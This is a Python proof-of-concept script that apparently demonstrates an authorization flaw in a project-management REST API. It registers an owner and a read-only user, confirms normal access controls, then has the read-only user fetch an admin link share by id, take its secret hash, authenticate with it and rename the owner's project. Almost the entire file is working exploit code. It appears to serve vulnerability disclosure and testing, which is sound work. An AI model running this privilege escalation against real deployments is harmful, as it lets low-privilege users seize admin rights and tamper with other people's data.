import json, sys, random, string, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:3456'
API = BASE + '/api/v1'

def req(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(API + path, data=data, method=method)
    r.add_header('Content-Type', 'application/json')
    if token:
        r.add_header('Authorization', 'Bearer ' + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors='replace')

def fail(msg):
    print('FAIL:', msg)
    sys.exit(1)

sfx = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
pw = 'Passw0rd!' + sfx

def user(name):
    st, b = req('POST', '/register', {'username': name, 'email': name + '@example.com', 'password': pw})
    if st not in (200, 201):
        fail('register %s: %s %s' % (name, st, b))
    st, b = req('POST', '/login', {'username': name, 'password': pw})
    if st != 200:
        fail('login %s: %s %s' % (name, st, b))
    return b['token']

owner_name, reader_name = 'owner' + sfx, 'reader' + sfx
owner = user(owner_name)
reader = user(reader_name)

# Owner creates a project and an admin-level link share on it
st, proj = req('PUT', '/projects', {'title': 'secret ' + sfx}, owner)
if st not in (200, 201):
    fail('create project: %s %s' % (st, proj))
pid = proj['id']
st, share = req('PUT', '/projects/%d/shares' % pid, {'permission': 2, 'sharing_type': 0}, owner)
if st not in (200, 201):
    fail('create admin share: %s %s' % (st, share))
sid, real_hash = share['id'], share['hash']
print('[*] project %d, admin link share id %d created by owner' % (pid, sid))

# Owner shares the project READ-ONLY (permission 0) with reader
st, b = req('PUT', '/projects/%d/users' % pid, {'username': reader_name, 'permission': 0}, owner)
if st not in (200, 201):
    fail('share project with reader: %s %s' % (st, b))
print('[*] project shared read-only with', reader_name)

# Control 1: reader can read the project but not modify it
st, _ = req('GET', '/projects/%d' % pid, token=reader)
if st != 200:
    fail('reader cannot read project: %s' % st)
st, b = req('POST', '/projects/%d' % pid, {'title': 'pwned by reader'}, reader)
if st != 403:
    fail('control: reader update was not forbidden (%s %s)' % (st, b))
print('[control] reader UPDATE project ->', st)
# Control 2: listing link shares (which exposes hashes) is admin-only
st, b = req('GET', '/projects/%d/shares' % pid, token=reader)
if st != 403:
    fail('control: reader list shares not forbidden (%s %s)' % (st, b))
print('[control] reader GET /projects/%d/shares ->' % pid, st)

# Gap: reader reads the single share by id and gets its secret hash
st, b = req('GET', '/projects/%d/shares/%d' % (pid, sid), token=reader)
print('[gap] reader GET /projects/%d/shares/%d ->' % (pid, sid), st)
if st != 200 or not isinstance(b, dict) or b.get('hash') != real_hash:
    fail('single share read did not leak hash: %s %s' % (st, b))
print('[gap] leaked hash of admin share (permission=%s): %s' % (b.get('permission'), b['hash']))

# Escalation: authenticate with the leaked hash -> admin link share token
st, b = req('POST', '/shares/%s/auth' % b['hash'], {})
if st != 200 or 'token' not in b:
    fail('auth with leaked hash: %s %s' % (st, b))
admin_tok = b['token']
new_title = 'pwned by reader ' + sfx
st, b = req('POST', '/projects/%d' % pid, {'title': new_title}, admin_tok)
print('[gap] update project with leaked admin share token ->', st)
if st != 200:
    fail('update with leaked token: %s %s' % (st, b))
st, b = req('GET', '/projects/%d' % pid, token=owner)
if st != 200 or b.get('title') != new_title:
    fail('owner does not see change: %s %s' % (st, b))
print('[gap] owner now sees project title:', b['title'])
print('PROOF: OK')
sys.exit(0)
